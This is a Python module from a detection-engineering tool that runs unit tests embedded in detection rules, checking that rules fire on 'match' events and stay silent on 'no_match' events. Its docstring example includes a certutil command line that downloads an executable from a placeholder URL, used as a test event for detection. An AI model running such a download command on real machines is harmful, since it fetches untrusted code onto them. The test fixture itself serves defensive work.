"""Detection-as-code unit tests embedded in rules.

A rule may carry a ``tests`` block::

    tests:
      match:
        - {Image: 'C:\\Windows\\System32\\certutil.exe', CommandLine: 'certutil -urlcache -f http://x/a.exe'}
      no_match:
        - {Image: 'C:\\Windows\\System32\\certutil.exe', CommandLine: 'certutil -hashfile a.exe'}

``sigma-hunt test`` asserts that every ``match`` event fires the rule and
no ``no_match`` event does — the same way a unit test pins down behaviour,
so a rule tweak that silently breaks detection (or opens a false-positive
flood) fails CI instead of production.
"""

from __future__ import annotations

from dataclasses import dataclass

from .rules import RuleSet


@dataclass
class TestResult:
    __test__ = False  # not a pytest test class

    rule_id: str
    title: str
    passed: int
    failures: list[str]

    @property
    def ok(self) -> bool:
        return not self.failures


def run_rule_tests(ruleset: RuleSet) -> tuple[list[TestResult], list[str]]:
    """Return per-rule results plus the titles of rules that have no tests."""
    results: list[TestResult] = []
    untested: list[str] = []
    for rule in ruleset.rules:
        if not rule.tests:
            untested.append(rule.title)
            continue
        passed, failures = 0, []
        for expect, cases in (("match", rule.tests.get("match", [])), ("no_match", rule.tests.get("no_match", []))):
            for i, ev in enumerate(cases):
                if not isinstance(ev, dict):
                    failures.append(f"{expect}[{i}] is not an event map")
                    continue
                fired = rule.matches(ev)
                if fired == (expect == "match"):
                    passed += 1
                else:
                    verb = "did not fire" if expect == "match" else "fired unexpectedly"
                    failures.append(f"{expect}[{i}] {verb}: {ev}")
        results.append(TestResult(rule.id, rule.title, passed, failures))
    return results, untested
